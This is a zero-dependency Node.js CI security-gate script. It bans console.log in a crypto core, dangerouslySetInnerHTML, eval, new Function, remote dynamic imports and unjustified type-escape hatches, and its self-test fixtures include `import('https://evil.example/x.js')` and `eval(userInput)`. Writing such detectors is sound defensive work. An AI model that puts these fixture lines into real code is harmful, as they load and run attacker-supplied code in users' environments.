/**
 * 🔒 security-gate (phases.md 1.7.1.2) — a zero-dependency CI gate for the guardrails that ESLint
 * does not already enforce. It fails the build (exit 1) on any of:
 *
 *   1. `console.log(` inside packages/core/src   — rules.md §1: no logging on the crypto side.
 *                                                   (console.warn/error are allowed; log is not.)
 *   2. `dangerouslySetInnerHTML` anywhere in src  — rules.md §1: banned outright.
 *   3. a bare `any` type (`: any`, `as any`, `<any>`, `any[]`) with no reason comment
 *   4. an `as unknown as` double cast with no reason comment
 *   5. `@ts-ignore` / `@ts-expect-error` / `@ts-nocheck` with no reason comment
 *
 *   — 3, 4 and 5 are one rules.md §1 clause: "`any`, `as unknown as`, `@ts-ignore`/
 *     `@ts-expect-error` without a comment containing a reason AND an issue/task reference."
 *     They are escape hatches, not bans; the gate requires the escape to be *argued*.
 *
 * 🔒 HONEST LIMIT: the gate checks that a reason comment EXISTS and is more than punctuation.
 * It does NOT verify that the comment contains a real task reference — a human reviewer does
 * that. The rule text says "reason AND task ref"; the gate enforces the first half. Do not read
 * a passing gate as proof the second half holds.
 *
 * 🔒 WHY 4 AND 5 EXIST: `descriptor.ts` carried `bytes as unknown as [number, number, number,
 * number]` — an unchecked shape assertion on the ONE function parsing a public, versioned wire
 * format — through every CI run since task 1.2.3, because the gate only knew the word `any`.
 * A gate is only as good as its blind spots, which is why `selfTest()` below now runs first.
 *
 * This is a belt to ESLint's braces: `lint --max-warnings 0` catches these in the normal case, but
 * the gate runs even if someone disables a rule file-wide, and it is trivially auditable on its own.
 *
 * THIS SCRIPT has no dependencies and no config, so `node scripts/security-gate.mjs` runs in a bare
 * step with nothing installed. ⚠️ `pnpm gate` is no longer equivalent: it also runs `knip` (dead
 * files/exports/deps), which DOES need an install. If you want the dependency-free check alone,
 * call the script directly rather than the pnpm script.
 */
import { readdirSync, readFileSync, statSync } from 'node:fs';
import { join, relative } from 'node:path';
import { fileURLToPath } from 'node:url';

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const IGNORE_DIRS = new Set(['node_modules', 'dist', '.git', 'coverage', 'playwright-report', 'test-results', 'graphify-out']);
const CODE_EXT = /\.(ts|tsx|mts|cts|js|jsx|mjs|cjs)$/;

/** All source files under a directory, recursively, minus build output and vendored code. */
function* walk(dir) {
  let entries;
  try {
    entries = readdirSync(dir);
  } catch {
    return; // directory may not exist in a partial checkout — not a gate failure
  }
  for (const name of entries) {
    if (IGNORE_DIRS.has(name)) continue;
    const full = join(dir, name);
    if (statSync(full).isDirectory()) {
      yield* walk(full);
    } else if (CODE_EXT.test(name)) {
      yield full;
    }
  }
}

/**
 * Return the file as an array of CODE-ONLY lines: comment bodies (both `//` and `/* … *\/`) and
 * string/template literal CONTENTS are blanked to spaces, newlines preserved so line numbers hold.
 * This is what stops the gate matching a banned word that only appears inside a comment explaining
 * why we DON'T use it, or inside a test-fixture string.
 */
function codeLines(src) {
  let out = '';
  let i = 0;
  const n = src.length;
  // states: 0 code, 1 line-comment, 2 block-comment, 3 '…' , 4 "…" , 5 `…`
  let state = 0;
  while (i < n) {
    const c = src[i];
    const c2 = src[i + 1];
    if (c === '\n') {
      out += '\n';
      if (state === 1 || state === 3 || state === 4) state = 0; // // and '…"/" end at newline
      i++;
      continue;
    }
    if (state === 0) {
      if (c === '/' && c2 === '/') { state = 1; out += '  '; i += 2; continue; }
      if (c === '/' && c2 === '*') { state = 2; out += '  '; i += 2; continue; }
      if (c === "'") { state = 3; out += ' '; i++; continue; }
      if (c === '"') { state = 4; out += ' '; i++; continue; }
      if (c === '`') { state = 5; out += ' '; i++; continue; }
      out += c; i++; continue;
    }
    if (state === 2) {
      if (c === '*' && c2 === '/') { state = 0; out += '  '; i += 2; continue; }
      out += ' '; i++; continue;
    }
    // inside a string/template or line comment: blank it, but honour escapes in strings
    if ((state === 3 || state === 4 || state === 5) && c === '\\') { out += '  '; i += 2; continue; }
    if (state === 3 && c === "'") { state = 0; out += ' '; i++; continue; }
    if (state === 4 && c === '"') { state = 0; out += ' '; i++; continue; }
    if (state === 5 && c === '`') { state = 0; out += ' '; i++; continue; }
    out += ' '; i++;
  }
  return out.split('\n');
}

const ANY_PATTERNS = [/:\s*any\b/, /\bas\s+any\b/, /<\s*any\s*>/, /\bany\s*\[\s*\]/];
const UNKNOWN_CAST = /\bas\s+unknown\s+as\b/;

/**
 * 🔒 rules.md §1 bans four things together: `dangerouslySetInnerHTML`, `eval`, `new Function`, and
 * dynamic `import()` of remote URLs. Until 2026-08-07 only the FIRST was enforced anywhere — no
 * `no-eval`, no `no-implied-eval`, no `no-new-func` in eslint.config.mjs, and no rule here. A
 * written guardrail with zero enforcement is a comment.
 *
 * This also sits directly under the Web Store's remote-code policy, where the answer on the
 * Privacy tab is a flat "No". These rules are what make that answer checkable.
 *
 * ⚠️ `wasm-unsafe-eval` CONTAINS the substring "unsafe-eval", and it is a legitimate, audited CSP
 * directive (hash-wasm's Argon2id). EVAL_CALL is anchored on a call — `eval(` — so the CSP string
 * cannot trip it. Never loosen that to a bare /eval/.
 */
const EVAL_CALL = /(^|[^.\w])eval\s*\(/;
const NEW_FUNCTION = /\bnew\s+Function\s*\(/;
/** Dynamic import of an http(s) URL. A local `import('./x')` is normal and must not fire. */
const REMOTE_IMPORT = /\bimport\s*\(\s*[`'"]https?:\/\//;
/** Matched against the RAW line: these directives live inside comments, which codeLines() blanks. */
const TS_SUPPRESS = /@ts-(?:ignore|expect-error|nocheck)\b/;

/** A reason has to be words, not `// !` — eight characters is the cheapest filter that works. */
const MIN_REASON = 8;

/** Strip comment punctuation so `// x`, ` * x` and `/* x *\/` are all measured by their prose. */
function commentBody(line) {
  return (line ?? '')
    .trim()
    .replace(/^[/*\s]+/, '')
    .replace(/\*\/\s*$/, '')
    .trim();
}

/** True if THIS line carries a `//` or `/* … *\/` comment with real prose in it. */
function hasReason(rawLine) {
  const idx = rawLine.search(/\/\/|\/\*/);
  if (idx === -1) return false;
  return commentBody(rawLine.slice(idx)).length >= MIN_REASON;
}

/**
 * A `@ts-*` directive IS a comment, so hasReason() would always say yes. The justification must
 * therefore be either text trailing the directive on the same line, or a comment line above it.
 */
function hasDirectiveReason(rawLine, prevRawLine) {
  const match = TS_SUPPRESS.exec(rawLine);
  if (match) {
    const trailing = commentBody(rawLine.slice(match.index + match[0].length));
    if (trailing.length >= MIN_REASON) return true;
  }
  const prev = (prevRawLine ?? '').trim();
  if (!/^(\/\/|\*|\/\*)/.test(prev)) return false;
  return commentBody(prev).length >= MIN_REASON;
}

/**
 * The whole rule set for ONE line. Pure — no filesystem, no globals — so selfTest() can drive it
 * with fixtures. Returns an array of rule names (empty = clean).
 */
function checkLine({ codeLine, rawLine, prevRawLine, inCore }) {
  const hits = [];

  if (inCore && /\bconsole\s*\.\s*log\s*\(/.test(codeLine)) {
    hits.push('console.log in packages/core');
  }
  if (/dangerouslySetInnerHTML/.test(codeLine)) {
    hits.push('dangerouslySetInnerHTML');
  }
  if (!hasReason(rawLine)) {
    if (ANY_PATTERNS.some((re) => re.test(codeLine))) {
      hits.push('bare `any` type (needs reason + task ref)');
    }
    if (UNKNOWN_CAST.test(codeLine)) {
      hits.push('`as unknown as` double cast (needs reason + task ref)');
    }
  }
  if (TS_SUPPRESS.test(rawLine) && !hasDirectiveReason(rawLine, prevRawLine)) {
    hits.push('`@ts-*` suppression (needs reason + task ref)');
  }

  // 🔒 rules.md §1 — remote code. Banned outright; no reason comment makes these acceptable, which
  // is why they are not gated on hasReason() the way `any` and `as unknown as` are.
  if (EVAL_CALL.test(codeLine)) {
    hits.push('eval() — banned outright (rules.md §1, Web Store remote-code policy)');
  }
  if (NEW_FUNCTION.test(codeLine)) {
    hits.push('new Function() — banned outright (rules.md §1)');
  }
  if (REMOTE_IMPORT.test(rawLine)) {
    hits.push('dynamic import() of a remote URL — banned outright (rules.md §1)');
  }

  return hits;
}

/** Run every line of a fixture through checkLine and collect the rule names it fires. */
function scanFixture(src, inCore) {
  const raw = src.split('\n');
  const code = codeLines(src);
  return raw.flatMap((rawLine, i) =>
    checkLine({ codeLine: code[i] ?? '', rawLine, prevRawLine: raw[i - 1], inCore }),
  );
}

/**
 * 🔒 The gate tests itself before it tests the repo.
 *
 * Every rule gets a fixture that MUST be caught and a justified twin that MUST NOT be, so a
 * refactor cannot quietly neuter a rule — a broken regex then fails CI on the gate's own fixtures
 * instead of silently passing every file in the repo. This runs on every invocation: it is pure
 * string work, costs microseconds, and needs no test runner (the gate has no dependencies by
 * design and runs before install, so it cannot be a vitest file).
 */
function selfTest() {
  // [name, source, inCore, expected substring of the rule name]
  const MUST_FLAG = [
    ['console.log in core', 'console.log(seed);', true, 'console.log'],
    ['dangerouslySetInnerHTML', 'return <div dangerouslySetInnerHTML={h} />;', false, 'dangerouslySetInnerHTML'],
    ['`: any` annotation', 'function f(x: any) {}', false, 'bare `any`'],
    ['`as any` cast', 'const v = x as any;', false, 'bare `any`'],
    ['`<any>` cast', 'const v = <any>x;', false, 'bare `any`'],
    ['`any[]` type', 'const v: any[] = [];', false, 'bare `any`'],
    ['`as unknown as` cast', 'const v = b as unknown as [number, number];', false, 'as unknown as'],
    ['@ts-ignore, bare', '// @ts-ignore\nconst v = f();', false, '@ts-*'],
    ['@ts-expect-error, bare', '// @ts-expect-error\nconst v = f();', false, '@ts-*'],
    ['@ts-nocheck, bare', '// @ts-nocheck\nconst v = f();', false, '@ts-*'],
    ['@ts-ignore, punctuation only', '// @ts-ignore !\nconst v = f();', false, '@ts-*'],
    ['@ts-ignore under an empty comment', '//\n// @ts-ignore\nconst v = f();', false, '@ts-*'],
    ['eval call', 'const v = eval(userInput);', false, 'eval()'],
    ['eval with space', 'eval (x);', false, 'eval()'],
    ['new Function', 'const f = new Function("return 1");', false, 'new Function()'],
    ['remote dynamic import', "await import('https://evil.example/x.js');", false, 'remote URL'],
    ['remote dynamic import, double quotes', 'await import("http://evil.example/x.js");', false, 'remote URL'],
  ];

  // [name, source, inCore] — every one of these is legal and must stay silent
  const MUST_PASS = [
    ['console.warn in core', 'console.warn(msg);', true],
    ['console.log outside core', 'console.log(msg);', false],
    ['`any` inside a string', 'const s = "cast as any here";', false],
    ['`any` inside a comment', '// never write x as any in core', false],
    ['`as unknown as` inside a comment', '// we removed the as unknown as cast', false],
    ['justified `any`', 'const v = x as any; // ethers v6 types lack this overload (task 1.5.2)', false],
    ['justified `as unknown as`', 'const v = x as unknown as T; // vendored d.ts is wrong (task 1.6.1)', false],
    ['justified @ts-expect-error, trailing', '// @ts-expect-error upstream types omit it (task 1.4.4)\nconst v = f();', false],
    ['justified @ts-ignore, reason above', '// upstream d.ts is wrong here (task 1.4.4)\n// @ts-ignore\nconst v = f();', false],
    ['`anyOf` is not `any`', 'const s = { anyOf: [] };', false],
    ['a word ending in any', 'const company = 1;', false],
    // 🔒 The one that matters most: 'wasm-unsafe-eval' is a legitimate CSP directive that CONTAINS
    // the substring "unsafe-eval". A bare /eval/ rule would fire on every build and get switched
    // off. EVAL_CALL is anchored on the call parenthesis, so this must stay silent.
    ["'wasm-unsafe-eval' in a CSP string", `const csp = "script-src 'self' 'wasm-unsafe-eval'";`, false],
    ['a local dynamic import is normal', "const m = await import('./chunk.js');", false],
    ['a method named eval on an object', 'const r = parser.eval(expr);', false],
    ['the word evaluate', 'function evaluate(x) { return x; }', false],
    ['retrieval, which contains "eval"', 'const retrieval = 1;', false],
  ];

  const failures = [];

  for (const [name, src, inCore, expected] of MUST_FLAG) {
    const hits = scanFixture(src, inCore);
    if (!hits.some((h) => h.includes(expected))) {
      failures.push(`MISSED  ${name} — expected a hit containing "${expected}", got [${hits.join(', ') || 'nothing'}]`);
    }
  }

  for (const [name, src, inCore] of MUST_PASS) {
    const hits = scanFixture(src, inCore);
    if (hits.length > 0) {
      failures.push(`FALSE+  ${name} — expected no hits, got [${hits.join(', ')}]`);
    }
  }

  if (failures.length > 0) {
    console.error(`\n🔒 security-gate SELF-TEST FAILED — ${failures.length} broken rule(s):\n`);
    for (const f of failures) console.error(`  ${f}`);
    console.error('\nThe gate cannot vouch for the repo until it can vouch for itself. Fix the rules.\n');
    process.exit(1);
  }
}

selfTest();

const violations = [];
function fail(file, lineNo, rule, text) {
  violations.push({ file: relative(ROOT, file), lineNo, rule, text: text.trim().slice(0, 120) });
}

const CORE_SRC = join(ROOT, 'packages/core/src');
const SRC_ROOTS = [join(ROOT, 'packages/core/src'), join(ROOT, 'apps/extension/src'), join(ROOT, 'apps/extension/e2e')];

for (const srcRoot of SRC_ROOTS) {
  for (const file of walk(srcRoot)) {
    const inCore = file.startsWith(CORE_SRC);
    const src = readFileSync(file, 'utf8');
    const raw = src.split('\n'); // original text, for the reason-comment check + reporting
    const code = codeLines(src); // comments + string contents blanked out
    raw.forEach((rawLine, idx) => {
      for (const rule of checkLine({ codeLine: code[idx] ?? '', rawLine, prevRawLine: raw[idx - 1], inCore })) {
        fail(file, idx + 1, rule, rawLine);
      }
    });
  }
}

if (violations.length > 0) {
  console.error(`\n🔒 security-gate FAILED — ${violations.length} violation(s):\n`);
  for (const v of violations) {
    console.error(`  ${v.file}:${v.lineNo}  [${v.rule}]`);
    console.error(`      ${v.text}`);
  }
  console.error('\nEach is a rules.md §1 guardrail. Fix the code — do not weaken the gate.\n');
  process.exit(1);
}

console.log('🔒 security-gate passed — self-test ✓, no forbidden patterns in source.');
